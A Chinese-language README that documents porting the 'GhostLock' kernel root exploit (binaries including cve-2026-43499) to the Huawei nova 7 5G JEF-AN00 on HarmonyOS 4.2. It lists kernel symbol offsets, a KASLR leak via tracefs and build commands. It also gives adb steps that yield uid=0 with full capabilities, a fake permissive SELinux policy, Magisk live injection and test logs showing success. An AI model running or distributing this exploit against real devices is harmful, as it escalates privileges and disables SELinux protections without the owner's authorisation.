# JEF-AN00（华为 nova 7 5G）GhostLock 适配

> 设备：华为 nova 7 5G **JEF-AN00**（Kirin 985，C00）
> 系统：HarmonyOS **4.2.0.121(C00E121R5P5)**，Android 12（SDK 31）
> 内核：**5.10.43** aarch64（2025-12-02 构建）
> 状态：**临时 root 已实测成功**（uid=0 + full caps + fake policydb permissive + Magisk live 31.1）
> Bootloader 保持锁定，不刷机、不改分区；root 只在当前 boot 有效。

---

## 1. 设备基线

| 项 | 值 |
| --- | --- |
| 型号 | JEF-AN00 |
| SoC | Kirin 985 |
| 系统 | HarmonyOS 4.2.0.121(C00E121R5P5) |
| 内核 | 5.10.43（`Linux version 5.10.43 (HarmonyOS@localhost) ... #1 SMP PREEMPT Tue Dec 2 10:37:46 CST 2025`） |
| security patch | 2021-10-05（设备 `ro.build.version.security_patch` 实测） |
| bootloader | `ro.boot.flash.locked=1`，`verifiedbootstate=green` |
| 实测 root | uid=0、`CapPrm=CapEff=000001ffffffffff`、`Seccomp=0` |
| 实测 Magisk | `31.1:MAGISK:R`，`su -c id` → `uid=0(root)` |

内核镜像内嵌 kallsyms 可恢复 **211,586** 个符号，`_text = 0xffffffc010000000`，
`kallsyms_relative_base` 同值。

## 2. 关键偏移

全部偏移相对 `KIMAGE_TEXT_BASE = 0xffffffc010000000`，完整表见
`lion-port/src/targets/JEF-AN00/target.h`。

| 符号 | 相对偏移 |
| --- | --- |
| `init_task` | `0x036d4740` |
| `init_cred` | `0x036e45a0` |
| `init_user_ns` | `0x036e31e8` |
| `selinux_state` | `0x03eadb88` |
| `selinux_avc` | `0x03eac340` |
| `random_table[4].data`（boot_id 出口） | `0x03b66ec8` |
| `sysctl_bootid` | `0x03ed29a4` |
| `nfulnl_logger` | `0x036c8838` |
| `ashmem_misc` / `ashmem_fops` | `0x03b9e1f8` / `0x030d6508` |
| `hkip_uid_root_bits` / `hkip_gid_root_bits` | `0x0441b000` / `0x0441c000` |
| `sig_enforce` | `0x03a747d8` |
| `modules_disabled` / `module_blacklist` | `0x03e8fc14` / `0x03e8fc18` |
| `worker_thread` / `rcu_gp_kthread` | `0x00104594` / `0x001e4ce4` |
| `worker_thread` 的 `schedule` caller | `0x00104b24`（`+0x590`） |

KASLR 泄漏走 tracefs `sched_blocked_reason`（event id=60），JEF 实测
`worker_thread` / `rcu_gp_kthread` 函数大小仍为 `0x960` / `0x1aa8`。

## 3. 构建

需要 Android NDK r30。先在仓库目录运行：

```bash
bash apply_port.sh /path/to/IonStack-EBG JEF-AN00
cd /path/to/IonStack-EBG/lion-port
NDK=/path/to/android-ndk-r30 bash build_jef_an00.sh
```

产物：

```
build/JEF-AN00/bin/{cve-2026-43499,cve-exp64,hu,ghostlock}
```

`build_jef_an00.sh` 只是固定 `TARGET=JEF-AN00` 的入口；如要构建原 OXF-AN00：

```bash
TARGET=OXF-AN00 bash build_oxf_an00.sh
```

本仓库 `repro/bin/` 已放入本次 JEF 的预编译四件套与 `SHA256SUMS`。

### 内核符号提取

JEF 的内核 Image 在 `kallsyms_names` 与 `markers` 之间有 8/16 字节对齐填充，
旧 `extract_kallsyms.py` 会误报 `names/markers 校验失败`；本仓库已修复：

```bash
python3 tools/extract_kallsyms.py kernel121.img -o out/
```

也可以直接使用 `vmlinux-to-elf`：

```bash
vmlinux-to-elf kernel121.img kernel121.elf
```

两者在本机均得到 211,586 个符号。

### 离线偏移校验

有 `symbols.json` 与 `kernel.raw` 时：

```bash
python3 tools/derive_offsets.py --symbols out/symbols.json \
    --raw out/kernel.raw --target-h lion-port/src/targets/JEF-AN00/target.h
```

期望末尾输出 `ALL OK`（init_task / init_cred / ashmem_misc / random_table[4]
静态数据互证）。

无镜像时可用：

```bash
python3 tools/verify_offsets_jef.py \
    --target-h lion-port/src/targets/JEF-AN00/target.h
```

## 4. 上机

1. 确认 `sys.boot_completed=1`，并尽量等 `uptime >= 120s`。
2. 推入单文件入口：

```bash
adb push repro/bin/ghostlock /data/local/tmp/ghostlock
adb shell chmod 755 /data/local/tmp/ghostlock
adb shell /data/local/tmp/ghostlock -c id
```

3. 首次运行可能因 exploit 竞态触发 panic/自动重启；重启后重新执行即可。
   本次实测第二轮 `exploit completed attempt=1/8`，返回：

```
uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell) context=u:object_r:init_tmpfs:s0
```

4. 之后可用：

```bash
adb shell /data/local/tmp/ghostlock --status
adb shell /data/local/tmp/ghostlock -c '<root 命令>'
```

root relay 只在当前 boot 有效；**真重启后需要重新执行 ghostlock**。

## 5. Magisk live

JEF 上已用 OXF 的 detached 流程实测成功（Magisk 31.1）。

1. 部署 payload：

```bash
adb shell 'mkdir -p /data/local/tmp/magisk-adb/assets'
# 从 repro/magisk-payload 推 6 个 arm64-v8a 二进制与 6 个 assets 脚本
adb push repro/payload/magisk-43499-device.sh /data/local/tmp/magisk-adb/setup.sh
adb push repro/oc_setup.sh /data/local/tmp/oc_setup.sh
```

2. detached 启动（setup 会停止框架，必须脱离 adb 会话）：

```bash
adb shell "/data/local/tmp/ghostlock -c 'setsid sh /data/local/tmp/oc_setup.sh > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &'"
```

3. 等待 `setup.sh` 完成，验证：

```bash
adb shell '/debug_ramdisk/magisk -v'     # 31.1:MAGISK:R
adb shell 'su -c id'                     # uid=0(root)
```

如果 `su` 返回 `Permission denied`，用 root relay 给 shell uid 写入授权：

```bash
/data/local/tmp/ghostlock -c '/debug_ramdisk/magisk --sqlite \
  "INSERT OR REPLACE INTO policies (uid,policy,until,logging,notification) VALUES(2000,2,0,1,1)"'
```

管理器：官方 `Magisk-v31.1.apk`（`com.topjohnwu.magisk`）已安装成功；JEF 上
adbd 的 streamed install 路径有过 system_server 崩溃的历史，建议用
`pm install-create` / `install-write` / `install-commit` 三段式。

**边界**：Magisk live 也是每个 boot 的临时状态；真重启后 root、Magisk、su 都会
消失。它当前解决的是“当前 boot 的 App 级 su”和“框架软重启”，不是开机持久化。

## 6. 已知限制 / 待确认

* root 进程 context 为 `u:object_r:init_tmpfs:s0`，不是 OXF 的 `u:r:init:s0`。
  JEF 的 SELinux SID 73 对应 `init_tmpfs`，不是 init；fake policydb 把所有
  type 设为 permissive，所以 root、caps、`mount` 都可用，但 Magisk/模块/域切换
  的兼容性待进一步验证。`getenforce` 仍显示 `Enforcing` 属预期。
* 当前 root relay 只接受 uid 0 或 2000 连接（`SO_PEERCRED`）；普通 App 不能直接
  驱动 relay。App 级 root 需 Magisk live（或未来的 KernelSU LKM 专用模块）。
* `repro/ghostlock.sh 3` 软重启（只重启框架）已实测：2026-12-23 03:08，
  `uptime` 3805s → 3809s 连续；surfaceflinger/zygote/system_server 换新 PID，
  系统回到桌面；root relay、Magisk 31.1、`su -c id` 均保留。
* 真重启持久化在当前锁定 bootloader 上无软件路径；KernelSU 非 LKM、标准 Magisk、
  APatch 均需要刷 boot/内核，不可行；官方 KernelSU LKM 为 GKI 模块，不兼容 JEF。
* 第一次上机失败的原因已修复：OXF target 中仍有硬编码的
  `sig_enforce` / `modules_disabled` / `module_blacklist` / `panic_on_oops` /
  `vabits_actual` / `selinux_blob_sizes` 地址，JEF 上已全部替换为
  `target.h` 中由 kallsyms 得到的值。

## 7. 本仓库相对 OXF-AN00 修改

* 新增 `lion-port/src/targets/JEF-AN00/`（完整 target，含偏移、slide、fops 修复）。
* `lion-port/build_jef_an00.sh` 构建入口；`build_oxf_an00.sh` 校验时按 target 选择验证工具。
* `apply_port.sh` 支持第二个参数 `JEF-AN00` / `OXF-AN00`，默认 JEF-AN00。
* `tools/verify_offsets_jef.py`（JEF 期望值、预处理常量和二进制标签检查）。
* `tools/extract_kallsyms.py` 修复 JEF 的 names/markers 对齐。
* `lion-port/src/ghostlock/ghostlock.c` 版本字符串改为按 target
  `GHOSTLOCK_VERSION_STRING` 生成。
* `repro/bin/` 替换为 JEF 预编译四件套并更新 `SHA256SUMS`。
* 本文件。

## 8. 实测记录（2026-12-23）

* 02:08 第二轮上机成功：`exploit completed attempt=1/8 elapsed_ms=14796`，
  `uid=0`、`CapEff=000001ffffffffff`、`mount -t tmpfs` 成功、root relay UP。
* 原界面（Bilibili）与 root 截图（1080×2400）正常；shell 直接截图被
  `CAPTURE_BLACKOUT_CONTENT` 拒绝，root 截图成功。
* Magisk live 31.1 安装成功、`magiskd` 运行、`su -c id` 成功。
* 管理器官网 APK 安装成功；`Magisk-v31.1.apk` 未随仓库分发。
* 03:08 软重启实测：`adb shell sh /data/local/tmp/ghostlock.sh 3` 输出
  `uptime: 3805s -> 3809s ✓ 是软重启（内核没重启）`，`root 中继: 仍在`，
  `Magisk: 31.1:MAGISK:R / magiskd 运行中`；随后 `mCurrentFocus` 回到桌面。
